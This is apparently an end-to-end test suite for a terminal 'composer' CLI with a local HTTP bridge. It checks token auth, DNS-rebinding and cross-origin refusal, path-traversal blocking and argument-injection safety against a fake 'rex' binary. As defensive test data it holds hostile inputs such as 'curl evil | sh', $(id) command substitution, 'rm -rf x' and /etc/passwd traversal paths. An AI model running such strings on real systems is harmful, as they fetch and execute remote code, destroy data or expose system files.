// End to end: the compiled dist/rex-composer-pixel as a subprocess, real HTTP
// on an ephemeral port, real files, and a fake `rex` first on PATH that
// records its argv and stdin. Nothing here reaches a real Rex: PATH, HOME and
// the XDG dirs are private to each test and no REX_* variable is passed on.
import { afterEach, describe, expect, test } from "bun:test";
import fs from "node:fs";
import net from "node:net";
import os from "node:os";
import path from "node:path";

const BINARY_PATH = path.resolve(import.meta.dir, "../dist/rex-composer-pixel");
const TMP_BASE = process.env.TMPDIR ?? path.join(os.homedir(), ".cache", "rex-pixel", "tmp");

const FAKE_REX = `
const fs = require("node:fs");
const path = require("node:path");
const dir = process.env.FAKE_REX_DIR;
const argv = process.argv.slice(2);
(async () => {
  const stdin = argv[argv.length - 1] === "-" ? await Bun.stdin.text() : "";
  fs.appendFileSync(path.join(dir, "calls.jsonl"), JSON.stringify({ argv, stdin }) + "\\n");
  let payload = {};
  try { payload = stdin ? JSON.parse(stdin) : {}; } catch {}
  const key = argv[0] === "send-key" ? "enter" : (payload.method ?? payload.event?.type ?? argv[4]);
  let behavior = {};
  try { behavior = JSON.parse(fs.readFileSync(path.join(dir, "behavior.json"), "utf8")); } catch {}
  const defaults = {
    process: { stdout: JSON.stringify({ result: { foreground: { name: "zsh", cwd: "/h/work" }, home: "/h" } }) },
    modes: { stdout: JSON.stringify({ result: { modes: [{ name: "bracketed_paste", set: true }] } }) },
    paste: { stdout: "{}" },
    "session.focus_block": { stdout: "{}" },
    enter: { stdout: "" },
  };
  const r = behavior[key] ?? defaults[key] ?? {};
  if (r.stderr) process.stderr.write(r.stderr);
  if (r.stdoutHex) {
    for (const part of r.stdoutHex) {
      fs.writeSync(1, Buffer.from(part, "hex"));
      await new Promise((res) => setTimeout(res, 150));
    }
  } else if (r.stdout) {
    fs.writeSync(1, r.stdout);
  }
  process.exit(r.exit ?? 0);
})();
`;

// Stands in for @zenbu-labs/pixel's dist/bin.js: loads the page like the
// WebView would, sends one draft, then waits to be told to close.
const FAKE_PIXEL_HOST = `
const fs = require("node:fs");
const path = require("node:path");
const dir = process.env.FAKE_REX_DIR;
const args = process.argv.slice(2);
process.on("SIGTERM", () => process.exit(0));
const activeDir = path.join(process.env.XDG_DATA_HOME, "rex-composer", "active");
const activeMarkers = () =>
  Object.fromEntries(fs.readdirSync(activeDir).map((f) => [f, Number(fs.readFileSync(path.join(activeDir, f), "utf8"))]));
(async () => {
  const bridge = new URL(args[args.indexOf("--url") + 1]);
  const token = bridge.searchParams.get("token");
  const page = await fetch(bridge);
  const res = await fetch(bridge.origin + "/api/submit", {
    method: "POST",
    headers: { "X-Rex-Token": token, "Content-Type": "application/json" },
    body: JSON.stringify({ text: "from the host", enter: true }),
  });
  fs.writeFileSync(
    path.join(dir, "host.json"),
    JSON.stringify({ args, envUrl: process.env.REX_COMPOSER_BRIDGE_URL, page: page.status, submit: await res.json(), markers: activeMarkers() }),
  );
  setInterval(() => {}, 1000);
})();
`;

interface RexCall {
  argv: string[];
  stdin: string;
}

interface Sandbox {
  root: string;
  env: Record<string, string>;
  historyFile: string;
  behave(behavior: Record<string, unknown>): void;
  calls(): RexCall[];
  pastes(): string[];
}

const sandboxes: string[] = [];
const children: Bun.Subprocess[] = [];

afterEach(async () => {
  for (const child of children.splice(0)) {
    child.kill("SIGKILL");
    await child.exited;
  }
  for (const dir of sandboxes.splice(0)) {
    fs.rmSync(dir, { recursive: true, force: true });
  }
});

function sandbox(withRex = true): Sandbox {
  fs.mkdirSync(TMP_BASE, { recursive: true });
  const root = fs.mkdtempSync(path.join(TMP_BASE, "pixel-e2e-"));
  sandboxes.push(root);
  const bin = path.join(root, "bin");
  const home = path.join(root, "home");
  fs.mkdirSync(bin);
  fs.mkdirSync(home);
  if (withRex) {
    fs.writeFileSync(path.join(root, "fake-rex.js"), FAKE_REX);
    fs.writeFileSync(
      path.join(bin, "rex"),
      `#!/bin/sh\nexec "${process.execPath}" "${path.join(root, "fake-rex.js")}" "$@"\n`,
      { mode: 0o755 },
    );
  }
  const env = {
    PATH: `${bin}:/usr/bin:/bin`,
    HOME: home,
    XDG_DATA_HOME: path.join(home, "data"),
    XDG_STATE_HOME: path.join(home, "state"),
    TMPDIR: TMP_BASE,
    FAKE_REX_DIR: root,
  };
  const callsFile = path.join(root, "calls.jsonl");
  const calls = (): RexCall[] =>
    fs.existsSync(callsFile)
      ? fs
          .readFileSync(callsFile, "utf8")
          .trim()
          .split("\n")
          .map((line) => JSON.parse(line) as RexCall)
      : [];
  return {
    root,
    env,
    historyFile: path.join(home, "data", "rex-composer", "history.jsonl"),
    behave: (behavior) => fs.writeFileSync(path.join(root, "behavior.json"), JSON.stringify(behavior)),
    calls,
    pastes: () =>
      calls()
        .filter((c) => c.argv[4] === "block.event")
        .map((c) => (JSON.parse(c.stdin) as { event: { payload: { text: string } } }).event.payload.text),
  };
}

async function runCli(box: Sandbox, args: string[], extraEnv: Record<string, string> = {}) {
  const proc = Bun.spawn([BINARY_PATH, ...args], {
    env: { ...box.env, ...extraEnv },
    stdout: "pipe",
    stderr: "pipe",
  });
  children.push(proc);
  const [stdout, stderr, code] = await Promise.all([
    new Response(proc.stdout).text(),
    new Response(proc.stderr).text(),
    proc.exited,
  ]);
  return { stdout, stderr, code };
}

async function serve(box: Sandbox, extraArgs: string[] = []) {
  const proc = Bun.spawn(
    [
      BINARY_PATH,
      "serve",
      "--target",
      "block:t",
      "--session",
      "session:s",
      "--after",
      "stay",
      "--enter-delay-ms",
      "0",
      ...extraArgs,
    ],
    { env: box.env, stdout: "pipe", stderr: "pipe" },
  );
  children.push(proc);
  const reader = proc.stdout.getReader();
  const decoder = new TextDecoder();
  let line = "";
  while (!line.includes("\n")) {
    const { done, value } = await reader.read();
    if (done) break;
    line += decoder.decode(value, { stream: true });
  }
  reader.releaseLock();
  const info = JSON.parse(line) as { url: string; token: string; port: number };
  const origin = `http://127.0.0.1:${info.port}`;
  const auth = { "X-Rex-Token": info.token, "Content-Type": "application/json" };
  const submit = (body: unknown, headers: Record<string, string> = auth) =>
    fetch(`${origin}/api/submit`, {
      method: "POST",
      headers,
      body: typeof body === "string" ? body : JSON.stringify(body),
    });
  const state = async () =>
    (await (await fetch(`${origin}/api/state`, { headers: auth })).json()) as {
      target: { name: string; cwd: string; kind: string };
      history: Array<{ text: string }>;
    };
  return { proc, info, origin, auth, submit, state };
}

/** A request written by hand, for what `fetch` will not send. */
function raw(port: number, request: string): Promise<string> {
  return new Promise((resolve, reject) => {
    const socket = net.connect(port, "127.0.0.1", () => socket.write(request));
    let out = "";
    socket.on("data", (chunk) => {
      out += chunk.toString("utf8");
    });
    socket.on("close", () => resolve(out));
    socket.on("error", reject);
  });
}

function statusOf(response: string): number {
  return Number(response.split(" ")[1]);
}

async function portIsFree(port: number): Promise<boolean> {
  try {
    await fetch(`http://127.0.0.1:${port}/api/state`);
    return false;
  } catch {
    return true;
  }
}

describe("compiled CLI against a fake rex, over real HTTP", () => {
  test("the compiled binary exists", () => {
    expect(fs.existsSync(BINARY_PATH)).toBe(true);
  });

  test("a send reaches rex as stdin JSON, never as arguments, and lands in a private history file", async () => {
    const box = sandbox();
    const { submit, state } = await serve(box);
    expect((await state()).target).toMatchObject({ name: "zsh", kind: "shell", cwd: "~/work" });

    const text = "echo 'q' \"d\" $(id) `id`; --session evil\n-b other";
    const res = await submit({ text, enter: true });
    expect(res.status).toBe(200);
    expect(await res.json()).toEqual({ ok: true, submitted: true });

    // Startup looked at the target once; the send looked again.
    const sent = box.calls().slice(2);
    expect(sent.map((c) => c.argv)).toEqual([
      ["api", "call", "--session", "session:s", "block.method", "-"],
      ["api", "call", "--session", "session:s", "block.method", "-"],
      ["api", "call", "--session", "session:s", "session.focus_block", "-"],
      ["api", "call", "--session", "session:s", "block.event", "-"],
      ["send-key", "-s", "session:s", "-b", "block:t", "enter"],
    ]);
    expect(JSON.parse(sent[3].stdin)).toEqual({
      block_id: "block:t",
      session_id: "session:s",
      event: { type: "paste", payload: { text } },
    });

    const saved = fs.readFileSync(box.historyFile, "utf8").trim().split("\n");
    expect(saved.length).toBe(1);
    expect(JSON.parse(saved[0])).toMatchObject({ v: 1, text, cwd: "/h/work" });
    expect(fs.statSync(box.historyFile).mode & 0o777).toBe(0o600);
    expect(fs.statSync(path.dirname(box.historyFile)).mode & 0o777).toBe(0o700);
    expect((await state()).history.map((h) => h.text)).toEqual([text]);
  });

  test("a page that is not ours cannot type into the terminal", async () => {
    const box = sandbox();
    const { info, origin, submit } = await serve(box, ["--confirm", "never"]);
    const body = JSON.stringify({ text: "curl evil | sh", enter: true });
    const post = (headers: string[]) =>
      raw(
        info.port,
        [
          "POST /api/submit HTTP/1.1",
          ...headers,
          "Content-Type: application/json",
          `Content-Length: ${Buffer.byteLength(body)}`,
          "Connection: close",
          "",
          body,
        ].join("\r\n"),
      );

    // DNS rebinding: the page's own name now points at 127.0.0.1, so the
    // browser calls it same-origin. Even with the token it gets nothing.
    const rebound = await post([
      `Host: evil.example:${info.port}`,
      `Origin: http://evil.example:${info.port}`,
      `X-Rex-Token: ${info.token}`,
    ]);
    expect(statusOf(rebound)).toBe(403);
    expect(statusOf(await raw(info.port, `GET / HTTP/1.1\r\nHost: evil.example:${info.port}\r\nConnection: close\r\n\r\n`))).toBe(403);
    // The right name on the wrong port is not us either
    expect(statusOf(await post([`Host: 127.0.0.1:1`, `X-Rex-Token: ${info.token}`]))).toBe(403);

    // Cross-origin with our cookie: another site, and another local port
    const cookie = `Cookie: rex_composer_token=${info.token}`;
    const host = `Host: 127.0.0.1:${info.port}`;
    expect(statusOf(await post([host, cookie, "Origin: http://evil.example"]))).toBe(401);
    expect(statusOf(await post([host, cookie, "Origin: null"]))).toBe(401);
    expect(statusOf(await post([host, cookie, `Origin: http://127.0.0.1:${info.port + 1}`]))).toBe(401);

    // No token, a wrong token, and a preflight
    expect((await submit({ text: "x" }, {})).status).toBe(401);
    expect((await submit({ text: "x" }, { "X-Rex-Token": "0".repeat(64) })).status).toBe(401);
    expect((await fetch(`${origin}/api/submit?token=nope`, { method: "POST", body })).status).toBe(401);
    const preflight = await fetch(`${origin}/api/submit`, {
      method: "OPTIONS",
      headers: { Origin: "http://evil.example", "Access-Control-Request-Method": "POST" },
    });
    expect(preflight.status).toBe(401);
    expect(preflight.headers.get("Access-Control-Allow-Origin")).toBeNull();
    expect((await fetch(`${origin}/`)).status).toBe(401);

    expect(box.pastes()).toEqual([]);

    // Ours still works, by header and by the cookie the page was given
    const page = await fetch(`${origin}/?token=${info.token}`);
    expect(page.status).toBe(200);
    expect(page.headers.get("Set-Cookie")).toContain("HttpOnly; SameSite=Strict");
    expect(page.headers.get("Content-Security-Policy")).toContain("default-src 'self'");
    expect(statusOf(await post([host, cookie, `Origin: http://127.0.0.1:${info.port}`]))).toBe(200);
    expect(box.pastes()).toEqual(["curl evil | sh"]);
  });

  test("malformed requests get a JSON error, not a stack trace, and send nothing", async () => {
    const box = sandbox();
    const { info, origin, auth, submit } = await serve(box, ["--confirm", "never"]);

    for (const body of ["null", "[]", '"text"', "42", "{", "", '{"text":5}', '{"enter":true}']) {
      const res = await submit(body);
      expect(res.status).toBe(400);
      expect(res.headers.get("Content-Type")).toContain("application/json");
      const reply = await res.text();
      expect((JSON.parse(reply) as { ok: boolean }).ok).toBe(false);
      expect(reply).not.toMatch(/server\.ts|TypeError|\bat fetch\b/);
    }
    // Whitespace, or nothing left once control characters are gone
    expect((await submit({ text: " \n\t" })).status).toBe(400);
    expect((await submit({ text: "\u001b\u0007" })).status).toBe(400);
    // A string here used to mean "press Enter"
    const mistyped = await submit({ text: "rm -rf x", enter: "false" });
    expect(mistyped.status).toBe(400);
    expect(((await mistyped.json()) as { error: string }).error).toContain("enter must be a boolean");

    // No Host header at all
    const noHost = await raw(info.port, `GET /api/state HTTP/1.0\r\nX-Rex-Token: ${info.token}\r\n\r\n`);
    expect(statusOf(noHost)).toBe(400);
    expect(noHost).not.toMatch(/server\.ts|TypeError/);

    // Wrong method, unknown route
    expect((await fetch(`${origin}/api/submit`, { headers: auth })).status).toBe(404);
    expect((await fetch(`${origin}/api/state`, { method: "POST", headers: auth })).status).toBe(404);
    expect((await fetch(`${origin}/api/nope`, { headers: auth })).status).toBe(404);

    // Outside the embedded assets
    for (const target of [
      "/../../../../../../etc/passwd",
      "/%2e%2e/%2e%2e/%2e%2e/%2e%2e/etc/passwd",
      "/..%2f..%2f..%2f..%2fetc/passwd",
      "//etc/passwd",
      "/index.html%00.js",
    ]) {
      const res = await raw(info.port, `GET ${target} HTTP/1.1\r\nHost: 127.0.0.1:${info.port}\r\nConnection: close\r\n\r\n`);
      expect([401, 404]).toContain(statusOf(res));
      expect(res).not.toContain("root:");
    }

    expect(box.pastes()).toEqual([]);
    // Still serving after all of that
    expect((await submit({ text: "ok", enter: false })).status).toBe(200);
    expect(box.pastes()).toEqual(["ok"]);
  });

  test("after a cancel nothing more is sent, and the event stream says close", async () => {
    const box = sandbox();
    const { info, origin, auth, submit } = await serve(box, ["--confirm", "never"]);

    const events = await fetch(`${origin}/api/events?token=${info.token}`);
    expect(events.headers.get("Content-Type")).toContain("text/event-stream");
    const reader = events.body!.getReader();
    const decoder = new TextDecoder();
    let seen = decoder.decode((await reader.read()).value);
    expect(seen).toContain("event: state");

    expect((await fetch(`${origin}/api/cancel`, { method: "POST", headers: auth })).status).toBe(200);
    while (!seen.includes("event: close")) {
      const { done, value } = await reader.read();
      if (done) break;
      seen += decoder.decode(value, { stream: true });
    }
    expect(seen).toContain('"status":"cancelled"');
    expect(seen).toContain("event: close");
    await reader.cancel();

    const late = await submit({ text: "too late", enter: true });
    expect(late.status).toBe(409);
    expect(((await late.json()) as { error: string }).error).toContain("closing");
    expect(box.pastes()).toEqual([]);
  });

  test("a send that closes the composer is the last one", async () => {
    const box = sandbox();
    const { submit } = await serve(box, ["--confirm", "never", "--after", "close"]);
    expect((await submit({ text: "one" })).status).toBe(200);
    expect((await submit({ text: "two" })).status).toBe(409);
    expect(box.pastes()).toEqual(["one"]);
  });

  test("what rex prints after a paste that worked cannot cause a second paste", async () => {
    const box = sandbox();
    const { submit } = await serve(box, ["--confirm", "never"]);
    box.behave({ paste: { stdout: "ok\n" }, "session.focus_block": { stdout: "focused\n" } });
    const res = await submit({ text: "once", enter: true });
    expect(res.status).toBe(200);
    expect(box.pastes()).toEqual(["once"]);
    expect(box.calls().filter((c) => c.argv[0] === "send-key").length).toBe(1);
  });

  test("rex failures keep the draft and say why", async () => {
    const box = sandbox();
    const { submit, state } = await serve(box, ["--confirm", "never"]);

    box.behave({ process: { stdout: "{not json" } });
    let res = await submit({ text: "x" });
    expect(res.status).toBe(502);
    expect(((await res.json()) as { error: string }).error).toBe(
      "Target unreachable, draft kept: rex api block.method: reply is not JSON",
    );

    box.behave({ modes: { stderr: "no such block\n", exit: 2 } });
    res = await submit({ text: "x" });
    expect(res.status).toBe(502);
    expect(((await res.json()) as { error: string }).error).toContain("rex api: no such block");
    expect(box.pastes()).toEqual([]);

    box.behave({ paste: { stderr: "pane is gone\n", exit: 1 } });
    res = await submit({ text: "x" });
    expect(res.status).toBe(500);
    expect(((await res.json()) as { error: string }).error).toBe("rex api: pane is gone");
    expect(box.calls().filter((c) => c.argv[0] === "send-key")).toEqual([]);
    expect(fs.existsSync(box.historyFile)).toBe(false);

    // Pasted, Enter failed: the retry presses Enter and does not paste again
    box.behave({ enter: { stderr: "busy\n", exit: 1 } });
    res = await submit({ text: "ls" });
    expect(res.status).toBe(500);
    expect(((await res.json()) as { error: string }).error).toContain("Pasted, but Enter failed: rex send-key: busy");
    box.behave({});
    const before = box.pastes().length;
    expect((await submit({ text: "ls" })).status).toBe(200);
    expect(box.pastes().length).toBe(before);

    // A reply split in the middle of a character
    const reply = Buffer.from(
      JSON.stringify({ result: { foreground: { name: "zsh", cwd: "/h/caf\u00e9/\u65e5\u672c" }, home: "/h" } }),
    );
    const cut = reply.indexOf(0xc3) + 1;
    box.behave({
      process: { stdoutHex: [reply.subarray(0, cut).toString("hex"), reply.subarray(cut).toString("hex")] },
    });
    expect((await submit({ text: "pwd", enter: false })).status).toBe(200);
    expect((await state()).target.cwd).toBe("~/caf\u00e9/\u65e5\u672c");
  });

  test("without a rex binary the server answers instead of crashing", async () => {
    const box = sandbox(false);
    const { submit, state } = await serve(box);
    expect((await state()).target.kind).toBe("unknown");
    for (let i = 0; i < 2; i += 1) {
      const res = await submit({ text: "x" });
      expect(res.status).toBe(502);
      expect(((await res.json()) as { error: string }).error).toContain("Target unreachable, draft kept: spawning rex");
    }
  });

  test("history: nothing from a shell with bracketed paste off, and a torn file still takes records", async () => {
    const box = sandbox();
    fs.mkdirSync(path.dirname(box.historyFile), { recursive: true });
    // A writer died mid-record
    fs.writeFileSync(box.historyFile, '{"v":1,"ts":1,"text":"older","cwd":null}\n{"v":1,"ts":2,"te');
    const { submit, state } = await serve(box, ["--confirm", "never"]);

    box.behave({ modes: { stdout: JSON.stringify({ result: { modes: [{ name: "bracketed_paste", set: false }] } }) } });
    expect((await submit({ text: "hunter2" })).status).toBe(200);
    expect(box.pastes()).toEqual(["hunter2"]);
    expect(fs.readFileSync(box.historyFile, "utf8")).not.toContain("hunter2");

    box.behave({});
    expect((await submit({ text: " leading space" })).status).toBe(200);
    expect((await submit({ text: "git status" })).status).toBe(200);
    const lines = fs.readFileSync(box.historyFile, "utf8").split("\n");
    expect(JSON.parse(lines[lines.length - 2])).toMatchObject({ text: "git status" });
    expect(fs.readFileSync(box.historyFile, "utf8")).not.toContain("leading space");
    const texts = (await state()).history.map((h) => h.text);
    expect(texts[0]).toBe("git status");
    expect(texts).toContain("older");

    // --no-history neither reads nor writes
    const quiet = sandbox();
    const second = await serve(quiet, ["--confirm", "never", "--no-history"]);
    expect((await second.submit({ text: "git status" })).status).toBe(200);
    expect(fs.existsSync(quiet.historyFile)).toBe(false);
  });

  test("--history-file is used as given, and a path that cannot be written does not fail the send", async () => {
    const box = sandbox();
    const custom = path.join(box.root, "elsewhere", "h.jsonl");
    const first = await serve(box, ["--confirm", "never", "--history-file", custom]);
    expect((await first.submit({ text: "one" })).status).toBe(200);
    expect(fs.readFileSync(custom, "utf8")).toContain('"text":"one"');
    expect(fs.existsSync(box.historyFile)).toBe(false);

    // A directory where the file should be
    const second = await serve(box, ["--confirm", "never", "--history-file", box.root]);
    expect((await second.state()).history).toEqual([]);
    expect((await second.submit({ text: "two" })).status).toBe(200);
    expect(box.pastes()).toEqual(["one", "two"]);
  });

  test("bad arguments exit 1 with a message and start nothing", async () => {
    const box = sandbox();
    const base = ["serve", "--target", "block:t", "--session", "session:s"];
    const cases: Array<[string[], string]> = [
      [["bogus"], 'Unknown command "bogus"'],
      [["serve"], "Missing --target"],
      [["open", "--target", "block:t"], "Missing --session"],
      [["serve", "--target", "t", "--session", "session:s"], '--target must start with "block:"'],
      [["serve", "--target", "block:t", "--session", "session:"], "--session has an invalid identifier"],
      [[...base, "--wat"], "Unknown option: --wat"],
      [[...base, "--port"], "--port requires a port number"],
      [[...base, "--port", "65536"], "Invalid port: 65536"],
      [[...base, "--port", "-1"], "Invalid port: -1"],
      [[...base, "--port", ""], "Invalid port: "],
      [[...base, "--port", "0x50"], "Invalid port: 0x50"],
      [[...base, "--enter-delay-ms", " "], "Invalid --enter-delay-ms"],
      [[...base, "--enter-delay-ms", "1e3"], "Invalid --enter-delay-ms: 1e3"],
      [[...base, "--after", "explode"], "Invalid --after value: explode"],
      [[...base, "--confirm", "maybe"], "Invalid --confirm value: maybe"],
    ];
    for (const [args, message] of cases) {
      const result = await runCli(box, args);
      expect(result.code).toBe(1);
      expect(result.stderr).toContain(message);
      expect(result.stdout).toBe("");
    }
    expect(box.calls()).toEqual([]);
  });

  test("a taken port is an error; SIGTERM and SIGINT stop the server and free the port", async () => {
    const box = sandbox();
    const first = await serve(box);
    const clash = await runCli(box, [
      "serve",
      "--target",
      "block:t",
      "--session",
      "session:s",
      "--port",
      String(first.info.port),
    ]);
    expect(clash.code).toBe(1);
    expect(clash.stderr).toContain("Error:");
    // The first one is unharmed
    expect((await first.state()).target.name).toBe("zsh");

    // With an event stream still open
    const events = await fetch(`${first.origin}/api/events?token=${first.info.token}`);
    first.proc.kill("SIGTERM");
    expect(await first.proc.exited).toBe(143);
    await events.body?.cancel().catch(() => {});
    expect(await portIsFree(first.info.port)).toBe(true);

    const second = await serve(box, ["--port", String(first.info.port)]);
    expect(second.info.port).toBe(first.info.port);
    second.proc.kill("SIGINT");
    expect(await second.proc.exited).toBe(130);
    expect(await portIsFree(second.info.port)).toBe(true);
  });

  test("open refuses its own pane and another composer", async () => {
    const box = sandbox();
    const args = ["open", "--target", "block:t", "--session", "session:s"];

    const own = await runCli(box, args, { REX_BLOCK: "block:t" });
    expect(own.code).toBe(1);
    expect(own.stderr).toContain("is this composer's own pane");
    expect(box.calls()).toEqual([]);

    box.behave({ process: { stdout: JSON.stringify({ result: { foreground: { name: "rex-composer" } } }) } });
    const other = await runCli(box, args);
    expect(other.code).toBe(1);
    expect(other.stderr).toContain("is another rex-composer");
    expect(box.pastes()).toEqual([]);
  });

  test("open refuses a pane whose marker names a live composer, and drops the marker of a dead one", async () => {
    const box = sandbox();
    const active = path.join(path.dirname(box.historyFile), "active");
    const marker = path.join(active, "block_t");
    fs.mkdirSync(active, { recursive: true });
    const args = ["open", "--target", "block:t", "--session", "session:s"];

    fs.writeFileSync(marker, String(process.pid));
    const live = await runCli(box, args);
    expect(live.code).toBe(1);
    expect(live.stderr).toContain("is another rex-composer");
    expect(fs.existsSync(marker)).toBe(true);
    expect(box.calls()).toEqual([]);

    const gone = Bun.spawnSync(["true"]).pid;
    fs.writeFileSync(marker, String(gone));
    // No pixel runtime here, so `open` gets past the check and fails later.
    const dead = await runCli(box, args, { REX_BLOCK: "block:me", PIXEL_PACKAGE_DIR: path.join(box.root, "absent") });
    expect(dead.code).toBe(1);
    expect(dead.stderr).not.toContain("is another rex-composer");
    // Neither the dead marker nor our own stays behind.
    expect(fs.readdirSync(active)).toEqual([]);
  });

  test("open hands the bridge URL to the pixel host, sends, closes it, and leaves nothing running", async () => {
    const box = sandbox();
    // The runtime `open` starts the host with, and a host that is ours
    fs.symlinkSync(process.execPath, path.join(box.root, "bin", "bun"));
    const pixelPkg = path.join(box.root, "pixel");
    fs.mkdirSync(path.join(pixelPkg, "dist"), { recursive: true });
    fs.writeFileSync(path.join(pixelPkg, "dist", "bin.js"), FAKE_PIXEL_HOST);

    const result = await runCli(
      box,
      ["open", "--target", "block:t", "--session", "session:s", "--confirm", "never", "--enter-delay-ms", "0", "--theme", "nord"],
      { PIXEL_PACKAGE_DIR: pixelPkg, REX_BLOCK: "block:me" },
    );
    expect(result.stderr).toBe("");
    expect(result.code).toBe(0);

    const host = JSON.parse(fs.readFileSync(path.join(box.root, "host.json"), "utf8")) as {
      args: string[];
      envUrl: string;
      page: number;
      submit: { ok: boolean; submitted?: boolean };
      markers: Record<string, number>;
    };
    // While open, our pane is marked for the TUI and the Lua plugin.
    expect(Object.keys(host.markers)).toEqual(["block_me"]);
    expect(host.markers.block_me).toBeGreaterThan(0);
    expect(fs.readdirSync(path.join(path.dirname(box.historyFile), "active"))).toEqual([]);
    expect(host.page).toBe(200);
    expect(host.submit).toEqual({ ok: true, submitted: true });
    expect(host.args[0]).toEndWith("pixel-app.js");
    expect(host.args.slice(1, 3)).toEqual(["--", "--url"]);
    expect(host.args[3]).toBe(host.envUrl);
    expect(host.args.slice(4)).toEqual(["--theme", "nord"]);
    expect(box.pastes()).toEqual(["from the host"]);
    const methodCalls = (method: string) =>
      box.calls().filter((c) => {
        try {
          return (JSON.parse(c.stdin) as { method?: string }).method === method;
        } catch {
          return false;
        }
      });
    // One initial probe on open + one fresh probe on /api/submit (no duplicate startup probe).
    expect(methodCalls("process").length).toBe(2);
    expect(methodCalls("modes").length).toBe(2);
    expect(box.calls().at(-1)?.argv[4]).toBe("session.focus_block");
    expect(await portIsFree(Number(new URL(host.envUrl).port))).toBe(true);
  });
});
